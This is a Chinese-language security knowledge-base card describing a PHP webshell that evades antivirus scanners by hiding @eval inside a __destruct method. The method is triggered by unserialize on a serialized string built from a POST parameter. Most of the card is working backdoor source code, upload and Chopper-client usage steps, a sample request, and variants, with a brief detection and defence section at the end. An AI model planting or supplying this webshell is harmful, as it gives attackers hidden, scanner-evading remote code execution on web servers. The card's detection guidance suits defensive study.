---
id: web-php-rce-deserialization-destruct-eval-evasion-webshell
title: 'PHP 反序列化型免杀 WebShell：POST 值拼进 O: 序列化串经 unserialize 触发 __destruct 内 @eval，静态查杀 0 检出'
type: scenario
domain: web
path: web/php/rce
technique: php-unserialize-destruct-eval-webshell-evasion
tags:
- php
- deserialization
- serialize
- destruct
- eval
- webshell
- evasion
- av-bypass
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1467
  verified_at: '2026-12-21T10:33:45+08:00'
  notes: 已对照原文与图01-05核对：0x02 的 GET 反序列化演示、0x03 的 class A 在 __destruct 内 @eval 属性值、POST test 按长度拼接 O 序列化串（长度取 strlen 加 1、值尾带分号）后 unserialize 触发，图02 phpinfo 执行、图03/04 管理客户端列目录与 whoami/net user、图05 查杀扫描 0 风险文件均与原文一致；原文未声明受影响版本（PHP 5.4.45 与 Windows 仅测试环境，未设 affected_versions），无 CVE；核对匿名化：查杀产品名、客户端名、作者名均未入卡，以两款常见查杀产品与菜刀类客户端泛指；dedup 无同 sink 重复卡，并列保留成立。
url: /docs/web/php/rce/web-php-rce-deserialization-destruct-eval-evasion-webshell/
draft: false
kb_aliases:
- 反序列化 webshell
- 反序列化一句话木马
- __destruct eval 木马
- unserialize webshell
- 反序列化免杀马
---

## 一句话结论

把 WebShell 写成「类定义 + 反序列化」的样子：页面把 POST 参数 `test` 按长度拼成 `O:1:"A":1:{s:4:"test";s:<len>:"<值>";}` 再 `unserialize()`，对象销毁时 `__destruct()` 中的 `@eval($this->test)` 执行其值——菜刀类客户端 POST 命令（`test=...`）即可；文件里没有 `eval($_POST)` 这类直连特征，作者实测两款常见 Webshell 查杀产品均报告 0 个风险文件。

## 原理

- PHP 反序列化还原对象时不保存方法，但对象销毁（引用计数归零/脚本结束）会自动触发 `__destruct()` 等魔术方法。
- 木马自行构造序列化串：`$len = strlen($test)+1; $pp = "O:1:\"A\":1:{s:4:\"test\";s:".$len.":\"".$test.";\";}"; unserialize($pp);`——`$test` 来自 `$_POST['test']`，序列化对象的属性值可控；`unserialize` 生成 A 对象，脚本结束时 `__destruct()` 执行 `@eval($this->test)`。
- 从静态查杀视角：文件是正常的类定义与序列化演示逻辑，`eval` 操作对象属性而不是与 `$_POST`/`$_GET` 超全局同现，常见的「eval/assert + 超全局直连」特征缺失；作者实测菜刀类管理工具可正常列目录和执行命令，两个 Webshell 查杀产品扫描均为 0 风险文件。
- 拼接串里被引号括起的字符串值实际是 `$test . ';'`（末尾多一个分号，所以 `s:<len>` 取 `strlen($test)+1`），`eval` 得到的是带结尾分号的完整语句。

## 触发条件

- 存在可写入该 PHP 文件的入口（上传/任意文件写/编辑器等），且文件可被 Web 服务器解析。
- 目标 PHP 未禁用 eval、无相应内容级 WAF 规则。
- 仅用于授权测试与防守研究。

## 利用步骤

1. 构造木马文件：`class A` 带 `__destruct(){ @eval($this->test); }`，主逻辑读 `$_POST['test']` 拼序列化串后 `unserialize($pp)`。
2. 把文件上传/写入 Web 目录（如 test.php）。
3. 用菜刀类客户端连接该 URL，参数名 `test`，发送 `test=phpinfo();` 等验证执行。
4. 通过同一参数执行任意 PHP 代码/系统命令。

## PoC

```php
<?php
class A{
    var $test = "demo";
    function __destruct(){
        @eval($this->test);
    }
}
$test = $_POST['test'];
$len = strlen($test)+1;
$pp = "O:1:\"A\":1:{s:4:\"test\";s:".$len.":\"".$test.";\";}";
$test_unser = unserialize($pp);
?>
```

```http
POST /test.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

test=phpinfo();
```

## 变体与关联

- 目标应用本身存在 `unserialize` 入口的漏洞利用见 [[web-php-deserialization-destruct-system-webshell-base64]]（`unserialize → __destruct → system` 并写马）；本卡是反向用法——把反序列化逻辑写进木马文件本身做隐蔽载体。
- 其他 PHP 免杀 Webshell 构造：[[web-php-rce-array-column-implode-extract-array-map-webshell-bypass]]、[[web-php-rce-assert-oneshell-request-waf-callback-base64-bypass]]。
- 变形：把 `__destruct` 换成 `__wakeup`/`__toString` 等魔术方法，或再叠加字符串拼接/变量变量；作者指出其它代码执行漏洞点在被发现前同样是一个正常文件，也可作木马载体。

## 检测与防御

- 检测：Web 目录新出现同时含 `unserialize(` 与 `__destruct`/`__wakeup` 且魔术方法里有 `eval`/`assert` 的文件；请求参数值本身是 PHP 代码并伴随 `O:` 序列化模式；语义/AST 级检测「对象属性流入 eval」的数据流。
- 防御：禁用 eval 或启用合适 WAF 规则；上传目录禁止 PHP 解析；文件完整性监控；查杀规则覆盖「魔术方法 + eval」组合。
